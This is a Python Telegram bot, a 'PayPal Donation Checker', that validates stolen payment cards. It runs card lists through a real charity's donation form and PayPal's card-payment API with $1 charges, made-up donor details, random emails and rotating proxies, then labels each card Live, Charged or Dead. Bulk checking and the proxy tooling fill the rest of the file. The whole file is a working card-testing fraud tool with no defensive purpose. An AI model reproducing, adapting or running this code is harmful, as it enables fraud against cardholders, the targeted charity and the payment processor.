import requests
import re
import random
import string
import os
import time
import threading
import json
from urllib.parse import urljoin
import telebot
from telebot.types import InlineKeyboardMarkup, InlineKeyboardButton
from flask import Flask

# ============================================================
# TELEGRAM CONFIG
# ============================================================

BOT_TOKEN = os.environ.get("TELEGRAM_TOKEN")
bot = telebot.TeleBot(BOT_TOKEN)

web_app = Flask(__name__)

@web_app.route('/')
def home():
    return "PayPal Donation Checker Bot is running"

@web_app.route('/health')
def health():
    return "OK"

# ============================================================
# PROXY MANAGEMENT
# ============================================================

PROXY_FILE = "live_proxies.txt"

def load_proxies():
    if not os.path.exists(PROXY_FILE):
        return []
    with open(PROXY_FILE, 'r') as f:
        return [line.strip() for line in f if line.strip()]

def save_proxy(proxy):
    proxies = load_proxies()
    if proxy not in proxies:
        with open(PROXY_FILE, 'a') as f:
            f.write(f"{proxy}\n")
        return True
    return False

def remove_all_proxies():
    if os.path.exists(PROXY_FILE):
        os.remove(PROXY_FILE)
        return True
    return False

def check_proxy(proxy):
    try:
        proxy_dict = {"http": f"http://{proxy}", "https": f"http://{proxy}"}
        response = requests.get("http://httpbin.org/ip", proxies=proxy_dict, timeout=10)
        return response.status_code == 200, proxy
    except Exception:
        return False, proxy

def check_all_proxies():
    proxies = load_proxies()
    if not proxies:
        return [], []
    live = []
    dead = []
    for proxy in proxies:
        is_live, _ = check_proxy(proxy)
        if is_live:
            live.append(proxy)
        else:
            dead.append(proxy)
    with open(PROXY_FILE, 'w') as f:
        f.write("\n".join(live))
    return live, dead

def get_next_proxy():
    proxies = load_proxies()
    if not proxies:
        return None
    index_file = "proxy_index.txt"
    index = 0
    if os.path.exists(index_file):
        with open(index_file, 'r') as f:
            index = int(f.read().strip())
    proxy = proxies[index % len(proxies)]
    index += 1
    with open(index_file, 'w') as f:
        f.write(str(index))
    return proxy

# ============================================================
# CARD PROCESSING FUNCTION
# ============================================================

def generate_email():
    domains = ["gmail.com", "outlook.com", "yahoo.com", "protonmail.com", "hotmail.com"]
    name = ''.join(random.choices(string.ascii_lowercase, k=12))
    return f"{name}@{random.choice(domains)}"

def process_card(card, proxy=None, retries=0):
    try:
        card_parts = card.strip().split("|")
        if len(card_parts) < 4:
            return {'status': False, 'response': 'Invalid card format (CC|MM|YY|CVV)', 'result': 'Error'}

        cc = card_parts[0].strip()
        mm = card_parts[1].strip()
        yy = card_parts[2].strip()
        cvv = card_parts[3].strip()

        if len(yy) == 2:
            yy = "20" + yy

        email = generate_email()
        s = requests.Session()
        
        if proxy:
            s.proxies.update({"http": f"http://{proxy}", "https": f"http://{proxy}"})

        headers = {
            'host': 'mylifebloom.co',
            'cache-control': 'max-age=0',
            'sec-ch-ua': '"Chromium";v="148", "Android WebView";v="148", "Not/A)Brand";v="99"',
            'sec-ch-ua-mobile': '?1',
            'sec-ch-ua-platform': '"Android"',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Linux; Android 16; 2409BRN2CA Build/BP2A.250605.031.A3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.7778.178 Mobile Safari/537.36',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'dnt': '1',
            'x-requested-with': 'mark.via.gp',
            'sec-fetch-site': 'none',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-user': '?1',
            'sec-fetch-dest': 'document',
            'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
            'priority': 'u=0, i',
        }

        response = s.get('https://mylifebloom.co/donations/support-the-lifebloom-cause/', headers=headers, timeout=30)
        hash_match = re.search(r'name="give-form-hash".*?value="([^"]+)"', response.text)
        if not hash_match:
            return {'status': False, 'response': 'Failed to extract form hash', 'result': 'Error'}
        form_hash = hash_match.group(1)

        files = {
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, '264-1'),
            'give-form-id': (None, '264'),
            'give-form-title': (None, 'Support the LifeBloom Cause'),
            'give-current-url': (None, 'https://mylifebloom.co/donations/support-the-lifebloom-cause/'),
            'give-form-url': (None, 'https://mylifebloom.co/donations/support-the-lifebloom-cause/'),
            'give-form-minimum': (None, '1.00'),
            'give-form-maximum': (None, '100000.00'),
            'give-form-hash': (None, form_hash),
            'give-price-id': (None, '0'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '1.00'),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'hsjsjs'),
            'give_last': (None, 'jwjwhwhw'),
            'give_email': (None, email),
            'give_agree_to_terms': (None, '1'),
            'give-gateway': (None, 'paypal-commerce'),
        }

        headers2 = {
            'host': 'mylifebloom.co',
            'sec-ch-ua-platform': '"Android"',
            'user-agent': 'Mozilla/5.0 (Linux; Android 16; 2409BRN2CA Build/BP2A.250605.031.A3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.7778.178 Mobile Safari/537.36',
            'sec-ch-ua': '"Chromium";v="148", "Android WebView";v="148", "Not/A)Brand";v="99"',
            'sec-ch-ua-mobile': '?1',
            'accept': '*/*',
            'origin': 'https://mylifebloom.co',
            'x-requested-with': 'mark.via.gp',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-mode': 'cors',
            'sec-fetch-dest': 'empty',
            'referer': 'https://mylifebloom.co/donations/support-the-lifebloom-cause/',
            'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
            'priority': 'u=1, i',
        }

        params = {'action': 'give_paypal_commerce_create_order'}
        response = s.post('https://mylifebloom.co/wp-admin/admin-ajax.php', params=params, headers=headers2, files=files, timeout=30)
        resp_json = response.json()
        order_id = resp_json['data']['id']

        headers3 = {
            'host': 'www.paypal.com',
            'sec-ch-ua-platform': '"Android"',
            'x-app-name': 'smart-payment-buttons',
            'paypal-client-context': '72N97200JN196742V',
            'sec-ch-ua': '"Chromium";v="148", "Android WebView";v="148", "Not/A)Brand";v="99"',
            'sec-ch-ua-mobile': '?1',
            'disable-set-cookie': 'true',
            'user-agent': 'Mozilla/5.0 (Linux; Android 16; 2409BRN2CA Build/BP2A.250605.031.A3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.7778.178 Mobile Safari/537.36',
            'accept': 'application/json',
            'content-type': 'application/json',
            'origin': 'https://www.paypal.com',
            'x-requested-with': 'mark.via.gp',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-mode': 'cors',
            'sec-fetch-dest': 'empty',
            'sec-fetch-storage-access': 'active',
            'referer': 'https://www.paypal.com/',
            'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
            'priority': 'u=1, i',
        }

        json_data = {
            'query': '\n        query GetCheckoutDetails($orderID: String!) {\n            checkoutSession(token: $orderID) {\n                cart {\n                    billingType\n                    productCode\n                    intent\n                    paymentId\n                    billingToken\n                    amounts {\n                        total {\n                            currencyValue\n                            currencyCode\n                            currencyFormatSymbolISOCurrency\n                        }\n                    }\n                    supplementary {\n                        initiationIntent\n                    }\n                    category\n                }\n                flags {\n                    isChangeShippingAddressAllowed\n                }\n                payees {\n                    merchantId\n                    email {\n                        stringValue\n                    }\n                }\n            }\n        }\n        ',
            'variables': {'orderID': order_id},
        }
        s.post('https://www.paypal.com/graphql?GetCheckoutDetails', headers=headers3, json=json_data, timeout=30)

        json_data = {
            'query': '\n            mutation UpdateClientConfig(\n                $orderID : String!,\n                $fundingSource : ButtonFundingSourceType!,\n                $integrationArtifact : IntegrationArtifactType!,\n                $userExperienceFlow : UserExperienceFlowType!,\n                $productFlow : ProductFlowType,\n                $buttonSessionID : String\n            ) {\n                updateClientConfig(\n                    token: $orderID,\n                    fundingSource: $fundingSource,\n                    integrationArtifact: $integrationArtifact,\n                    userExperienceFlow: $userExperienceFlow,\n                    productFlow: $productFlow,\n                    buttonSessionID: $buttonSessionID\n                )\n            }\n        ',
            'variables': {
                'orderID': order_id,
                'fundingSource': 'card',
                'integrationArtifact': 'PAYPAL_JS_SDK',
                'userExperienceFlow': 'INLINE',
                'productFlow': 'SMART_PAYMENT_BUTTONS',
            },
        }
        s.post('https://www.paypal.com/graphql?UpdateClientConfig', headers=headers3, json=json_data, timeout=30)

        headers4 = {
            'host': 'www.paypal.com',
            'upgrade-insecure-requests': '1',
            'user-agent': 'Mozilla/5.0 (Linux; Android 16; 2409BRN2CA Build/BP2A.250605.031.A3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.7778.178 Mobile Safari/537.36',
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8,application/signed-exchange;v=b3;q=0.7',
            'x-requested-with': 'mark.via.gp',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-mode': 'navigate',
            'sec-fetch-user': '?1',
            'sec-fetch-dest': 'iframe',
            'sec-fetch-storage-access': 'active',
            'referer': 'https://www.paypal.com/',
            'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
            'priority': 'u=0, i',
        }
        params = {
            'token': order_id,
            'sessionID': 'uid_b44f7ace06_mty6ntm6mta',
            'buttonSessionID': 'uid_a70d97da70_mty6ntm6mta',
            'locale.x': 'tr_TR',
            'commit': 'true',
            'style.submitButton.display': 'true',
            'hasShippingCallback': 'false',
            'env': 'production',
            'country.x': 'TR',
            'sdkMeta': 'eyJ1cmwiOiJodHRwczovL3d3dy5wYXlwYWwuY29tL3Nkay9qcz9pbnRlbnQ9Y2FwdHVyZSZ2YXVsdD1mYWxzZSZjdXJyZW5jeT1VU0QmY2xpZW50LWlkPUJBQU5ReThqeXo5aWMtbVJhTVQzTVY1cDFlWHBRMXZjakI5cTVGWE5rU0dMN1RxTV8ybHpROXBRRGNVSWxqMVhZb0RwZUZuUnZkU2ltVEQ1REUmZGlzYWJsZS1mdW5kaW5nPWNyZWRpdCZjb21wb25lbnRzPWJ1dHRvbnMmZW5hYmxlLWZ1bmRpbmc9dmVubW8iLCJhdHRycyI6eyJkYXRhLXBhcnRuZXItYXR0cmlidXRpb24taWQiOiJHaXZlV1BfU1BfUFBDUFYyIiwiZGF0YS11aWQiOiJ1aWRfaXNzY2hqcmpybmVvYXdld2llenJ5Y2lxaWNzaWxsIn19',
            'disable-card': '',
        }
        s.get('https://www.paypal.com/smart/card-fields', params=params, headers=headers4, timeout=30)

        headers5 = {
            'host': 'www.paypal.com',
            'sec-ch-ua-platform': '"Android"',
            'paypal-client-context': '72N97200JN196742V',
            'x-app-name': 'standardcardfields',
            'sec-ch-ua': '"Chromium";v="148", "Android WebView";v="148", "Not/A)Brand";v="99"',
            'sec-ch-ua-mobile': '?1',
            'paypal-client-metadata-id': '72N97200JN196742V',
            'user-agent': 'Mozilla/5.0 (Linux; Android 16; 2409BRN2CA Build/BP2A.250605.031.A3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.7778.178 Mobile Safari/537.36',
            'x-country': 'TR',
            'content-type': 'application/json',
            'accept': '*/*',
            'origin': 'https://www.paypal.com',
            'x-requested-with': 'mark.via.gp',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-mode': 'cors',
            'sec-fetch-dest': 'empty',
            'sec-fetch-storage-access': 'active',
            'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
            'priority': 'u=1, i',
        }

        json_data = {
            'query': '\n          query ($cardNumber: String!, $token: String!) {\n            currencyConversionFromCreditCard(cardNumber: $cardNumber, token: $token) {\n                spread\n                rateFormatted\n                to {\n                  currencySymbol\n                  currencyCode\n                  currencyFormatSymbolISOCurrency\n                }\n                from {\n                  currencySymbol\n                  currencyCode\n                  currencyFormatSymbolISOCurrency\n                }\n                feeRate\n            }\n          }\n        ',
            'variables': {'cardNumber': cc, 'token': order_id},
        }
        s.post('https://www.paypal.com/graphql?fetch_currency_conversion', headers=headers5, json=json_data, timeout=30)

        headers6 = {
            'host': 'www.paypal.com',
            'sec-ch-ua-platform': '"Android"',
            'paypal-client-context': order_id,
            'x-app-name': 'standardcardfields',
            'sec-ch-ua': '"Chromium";v="148", "Android WebView";v="148", "Not/A)Brand";v="99"',
            'sec-ch-ua-mobile': '?1',
            'paypal-client-metadata-id': '72N97200JN196742V',
            'user-agent': 'Mozilla/5.0 (Linux; Android 16; 2409BRN2CA Build/BP2A.250605.031.A3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/148.0.7778.178 Mobile Safari/537.36',
            'x-country': 'TR',
            'content-type': 'application/json',
            'accept': '*/*',
            'origin': 'https://www.paypal.com',
            'x-requested-with': 'mark.via.gp',
            'sec-fetch-site': 'same-origin',
            'sec-fetch-mode': 'cors',
            'sec-fetch-dest': 'empty',
            'sec-fetch-storage-access': 'active',
            'accept-language': 'tr-TR,tr;q=0.9,en-US;q=0.8,en;q=0.7',
            'priority': 'u=1, i',
        }

        json_data = {
            'query': '\n        mutation payWithCard(\n            $token: String!\n            $card: CardInput\n            $paymentToken: String\n            $phoneNumber: String\n            $firstName: String\n            $lastName: String\n            $shippingAddress: AddressInput\n            $billingAddress: AddressInput\n            $email: String\n            $currencyConversionType: CheckoutCurrencyConversionType\n            $installmentTerm: Int\n            $identityDocument: IdentityDocumentInput\n            $feeReferenceId: String\n        ) {\n            approveGuestPaymentWithCreditCard(\n                token: $token\n                card: $card\n                paymentToken: $paymentToken\n                phoneNumber: $phoneNumber\n                firstName: $firstName\n                lastName: $lastName\n                email: $email\n                shippingAddress: $shippingAddress\n                billingAddress: $billingAddress\n                currencyConversionType: $currencyConversionType\n                installmentTerm: $installmentTerm\n                identityDocument: $identityDocument\n                feeReferenceId: $feeReferenceId\n            ) {\n                flags {\n                    is3DSecureRequired\n                }\n                cart {\n                    intent\n                    cartId\n                    buyer {\n                        userId\n                        auth {\n                            accessToken\n                        }\n                    }\n                    returnUrl {\n                        href\n                    }\n                }\n                paymentContingencies {\n                    threeDomainSecure {\n                        status\n                        method\n                        redirectUrl {\n                            href\n                        }\n                        parameter\n                    }\n                }\n            }\n        }\n        ',
            'variables': {
                'token': order_id,
                'card': {
                    'cardNumber': cc,
                    'type': 'MASTER_CARD',
                    'expirationDate': f'{mm}/{yy}',
                    'postalCode': '27000',
                    'securityCode': cvv,
                },
                'phoneNumber': '5356431233',
                'firstName': 'obama',
                'lastName': 'smith',
                'billingAddress': {
                    'givenName': 'obama',
                    'familyName': 'smith',
                    'line1': 'sreet 62727',
                    'line2': None,
                    'city': 'adana',
                    'state': 'adana',
                    'postalCode': '27000',
                    'country': 'TR',
                },
                'shippingAddress': {
                    'givenName': 'obama',
                    'familyName': 'smith',
                    'line1': 'sreet 62727',
                    'line2': None,
                    'city': 'adana',
                    'state': 'adana',
                    'postalCode': '27000',
                    'country': 'TR',
                },
                'email': email,
                'currencyConversionType': 'PAYPAL',
            },
        }

        response = s.post('https://www.paypal.com/graphql?paywithcard', headers=headers6, json=json_data, timeout=30)
        response3 = response.json()

        lives = ["INVALID_SECURITY_CODE", "INVALID_BILLING_ADDRESS", "EXISTING_ACCOUNT_RESTRICTED", "is3DSecureRequired"]

        if "errors" in response3 and response3["errors"]:
            error_msg = response3["errors"][0]
            if "data" in error_msg and error_msg["data"]:
                if isinstance(error_msg["data"], list) and len(error_msg["data"]) > 0:
                    cash = error_msg["data"][0].get("code", "")
                elif isinstance(error_msg["data"], dict):
                    cash = error_msg["data"].get("error", "")
                else:
                    cash = error_msg.get("message", "Unknown error")
            else:
                cash = error_msg.get("message", "Unknown error")
        elif response3.get("data", {}).get("approveGuestPaymentWithCreditCard"):
            approve_data = response3["data"]["approveGuestPaymentWithCreditCard"]
            if approve_data.get("flags", {}).get("is3DSecureRequired"):
                cash = "is3DSecureRequired"
            else:
                cash = "Approved!"
        else:
            cash = "noseidk"

        if any(live_code in cash for live_code in lives):
            status = "Live"
        elif "Approved" in cash:
            status = "Charged"
        elif "INVALID_RESOURCE_ID" in cash:
            status = "Retry"
        else:
            status = "Dead"

        return {'status': True, 'response': cash, 'result': status}

    except Exception as error:
        if retries < 2:
            time.sleep(3)
            return process_card(card=card, proxy=proxy, retries=retries + 1)
        else:
            return {'status': False, 'response': f'Exception -> {str(error)}', 'result': 'Error'}

# ============================================================
# MASS CHECK FUNCTION
# ============================================================

def process_mass_check(chat_id, cards, use_proxy=True):
    results = []
    total = len(cards)
    live_cards = []
    charged_cards = []

    for idx, card in enumerate(cards, 1):
        proxy = get_next_proxy() if use_proxy and load_proxies() else None
        bot.send_message(chat_id, f"ðŸ”„ Checking [{idx}/{total}]: {card[:15]}...")
        
        result = process_card(card, proxy=proxy)
        results.append({"card": card, "result": result})
        
        if result.get('result') == "Live":
            live_cards.append(card)
        elif result.get('result') == "Charged":
            charged_cards.append(card)
        
        time.sleep(2)

    output_file = f"results_{chat_id}.txt"
    with open(output_file, 'w') as f:
        f.write(f"Total cards: {total}\n")
        f.write(f"Live: {len(live_cards)}\n")
        f.write(f"Charged: {len(charged_cards)}\n")
        f.write("=" * 50 + "\n\n")
        for item in results:
            f.write(f"{item['card']} >> {item['result']['result']} - {item['result']['response']}\n")

    summary = f"""âœ… MASS CHECK COMPLETE

ðŸ“Š Total: {total}
ðŸ’š Live: {len(live_cards)}
ðŸ’° Charged: {len(charged_cards)}
ðŸ’€ Dead: {total - len(live_cards) - len(charged_cards)}

ðŸ“ Results saved to file
"""
    bot.send_message(chat_id, summary)
    
    with open(output_file, 'rb') as f:
        bot.send_document(chat_id, f, caption=f"Results - Live: {len(live_cards)} | Charged: {len(charged_cards)}")
    
    os.remove(output_file)

# ============================================================
# TELEGRAM BOT HANDLERS
# ============================================================

@bot.message_handler(commands=['start'])
def start_command(message):
    bot.reply_to(message, """ðŸ’³ *PayPal Donation Checker Bot*

*Commands:*
/check `CC|MM|YY|CVV` - Single card check
/mass - Upload .txt file for mass check
/proxy - Proxy management
/help - Help

*Example:*
`/check 4111111111111111|12|26|123`

*Results:*
âœ… LIVE - Card is valid
ðŸ’° CHARGED - $1 donated
âŒ DEAD - Card invalid/declined
""", parse_mode='Markdown')

@bot.message_handler(commands=['help'])
def help_command(message):
    bot.reply_to(message, """*How to use:*

1. *Single check:* `/check 4111111111111111|12|26|123`
2. *Mass check:* `/mass` then send .txt file
3. *Add proxy:* `/http IP:PORT`
4. *Manage proxies:* `/proxy`

*File format for mass check:*

""", parse_mode='Markdown')

@bot.message_handler(commands=['check'])
def check_command(message):
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(message, "Usage: `/check 4111111111111111|12|26|123`", parse_mode='Markdown')
        return
    
    card = parts[1].strip()
    msg = bot.reply_to(message, f"ðŸ”„ Checking card...")
    
    proxy = get_next_proxy() if load_proxies() else None
    result = process_card(card, proxy=proxy)
    
    emoji = {"Live": "âœ…", "Charged": "ðŸ’°", "Dead": "âŒ", "Retry": "âš ï¸", "Error": "ðŸš«"}.get(result['result'], "â“")
    
    response = f"""{emoji} *Result: {result['result']}*

ðŸ’³ *Card:* `{card}`
ðŸ“ *Response:* {result['response']}
"""
    bot.edit_message_text(response, chat_id=message.chat.id, message_id=msg.message_id, parse_mode='Markdown')

@bot.message_handler(commands=['mass'])
def mass_command(message):
    msg = bot.reply_to(message, "ðŸ“ *Send a `.txt` file* with one card per line\n\nFormat: `4111111111111111|12|26|123`\n\nExample:\n```\n4111111111111111|12|26|123\n5111111111111111|01|27|456\n```", parse_mode='Markdown')
    bot.register_next_step_handler(msg, wait_for_file)

def wait_for_file(message):
    if message.text and message.text.lower() == '/cancel':
        bot.reply_to(message, "âŒ Mass check cancelled")
        return
    
    if not message.document:
        bot.reply_to(message, "âŒ Please send a `.txt` file")
        return
    
    if not message.document.file_name.endswith('.txt'):
        bot.reply_to(message, f"âŒ File must be `.txt` (got: {message.document.file_name})")
        return
    
    file_id = message.document.file_id
    chat_id = message.chat.id
    
    markup = InlineKeyboardMarkup()
    markup.add(
        InlineKeyboardButton("âœ… Use Proxies", callback_data=f"mass_proxy_{chat_id}_{file_id}"),
        InlineKeyboardButton("âŒ No Proxies", callback_data=f"mass_noproxy_{chat_id}_{file_id}")
    )
    bot.reply_to(message, "ðŸŒ *Use proxies for mass check?*", parse_mode='Markdown', reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith('mass_'))
def handle_mass_check(call):
    try:
        parts = call.data.split('_')
        if len(parts) < 4:
            bot.answer_callback_query(call.id, "Error: Invalid callback data")
            return
        
        proxy_choice = parts[1]
        chat_id = int(parts[2])
        file_id = parts[3]
        
        if not file_id:
            bot.send_message(chat_id, "âŒ Invalid file")
            return
        
        bot.answer_callback_query(call.id, "ðŸ“¥ Downloading file...")
        
        file_info = bot.get_file(file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        
        text = downloaded_file.decode('utf-8', errors='ignore')
        cards = []
        for line in text.split('\n'):
            line = line.strip()
            if line and '|' in line:
                cards.append(line)
        
        if not cards:
            bot.send_message(chat_id, "âŒ No valid cards found in file")
            return
        
        use_proxy = (proxy_choice == 'proxy')
        bot.send_message(chat_id, f"ðŸ“Š Found {len(cards)} cards in file")
        bot.send_message(chat_id, f"ðŸš€ Starting mass check\nðŸ“Š Total: {len(cards)}\nðŸŒ Proxies: {'Enabled' if use_proxy else 'Disabled'}")
        
        thread = threading.Thread(target=process_mass_check, args=(chat_id, cards, use_proxy))
        thread.daemon = True
        thread.start()
        
    except Exception as e:
        bot.send_message(chat_id, f"âŒ Error: {str(e)[:100]}")

@bot.message_handler(commands=['proxy'])
def proxy_menu(message):
    proxies = load_proxies()
    markup = InlineKeyboardMarkup()
    markup.add(
        InlineKeyboardButton("âž• Add Proxy", callback_data="proxy_add"),
        InlineKeyboardButton("ðŸ” Check All", callback_data="proxy_check"),
        InlineKeyboardButton("ðŸ“‹ List", callback_data="proxy_list"),
        InlineKeyboardButton("ðŸ—‘ï¸ Remove All", callback_data="proxy_removeall")
    )
    bot.reply_to(message, f"ðŸ”§ *Proxy Management*\nðŸ“¦ Total: {len(proxies)}", parse_mode='Markdown', reply_markup=markup)

@bot.callback_query_handler(func=lambda call: call.data.startswith('proxy_'))
def handle_proxy_actions(call):
    action = call.data.replace('proxy_', '')
    
    if action == 'add':
        msg = bot.send_message(call.message.chat.id, "Send proxy: `IP:PORT`", parse_mode='Markdown')
        bot.register_next_step_handler(msg, add_proxy_handler)
    
    elif action == 'check':
        bot.send_message(call.message.chat.id, "ðŸ” Checking proxies...")
        live, dead = check_all_proxies()
        bot.send_message(call.message.chat.id, f"âœ… Live: {len(live)}\nâŒ Dead removed: {len(dead)}")
    
    elif action == 'list':
        proxies = load_proxies()
        if not proxies:
            bot.send_message(call.message.chat.id, "ðŸ“­ No proxies saved")
        else:
            msg = "ðŸ“‹ *Saved proxies:*\n" + "\n".join(proxies[:20])
            bot.send_message(call.message.chat.id, msg, parse_mode='Markdown')
    
    elif action == 'removeall':
        remove_all_proxies()
        bot.send_message(call.message.chat.id, "ðŸ—‘ï¸ All proxies removed")
    
    bot.answer_callback_query(call.id)

def add_proxy_handler(message):
    proxy = message.text.strip()
    if not re.match(r'^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{2,5}$', proxy):
        bot.reply_to(message, "âŒ Invalid format. Use: `IP:PORT`", parse_mode='Markdown')
        return
    
    bot.send_message(message.chat.id, "ðŸ” Testing proxy...")
    is_live, _ = check_proxy(proxy)
    
    if is_live:
        if save_proxy(proxy):
            bot.reply_to(message, f"âœ… Proxy added: `{proxy}`", parse_mode='Markdown')
        else:
            bot.reply_to(message, "âš ï¸ Proxy already exists")
    else:
        bot.reply_to(message, f"âŒ Proxy dead - not added: `{proxy}`", parse_mode='Markdown')

@bot.message_handler(commands=['http'])
def add_http(message):
    parts = message.text.split(maxsplit=1)
    if len(parts) < 2:
        bot.reply_to(message, "Usage: `/http IP:PORT`", parse_mode='Markdown')
        return
    
    proxy = parts[1].strip()
    if not re.match(r'^\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}:\d{2,5}$', proxy):
        bot.reply_to(message, "âŒ Invalid format. Use: `IP:PORT`", parse_mode='Markdown')
        return
    
    bot.send_message(message.chat.id, "ðŸ” Testing proxy...")
    is_live, _ = check_proxy(proxy)
    
    if is_live:
        if save_proxy(proxy):
            bot.reply_to(message, f"âœ… Proxy added: `{proxy}`", parse_mode='Markdown')
        else:
            bot.reply_to(message, "âš ï¸ Proxy already exists")
    else:
        bot.reply_to(message, f"âŒ Proxy dead - not added", parse_mode='Markdown')

# ============================================================
# MAIN
# ============================================================

def run_bot():
    while True:
        try:
            print("ðŸ¤– Bot is running...")
            bot.infinity_polling(timeout=60)
        except Exception as e:
            print(f"Bot error: {e}")
            time.sleep(5)

if __name__ == "__main__":
    bot_thread = threading.Thread(target=run_bot)
    bot_thread.daemon = True
    bot_thread.start()
    
    port = int(os.environ.get("PORT", 8080))
    web_app.run(host="0.0.0.0", port=port)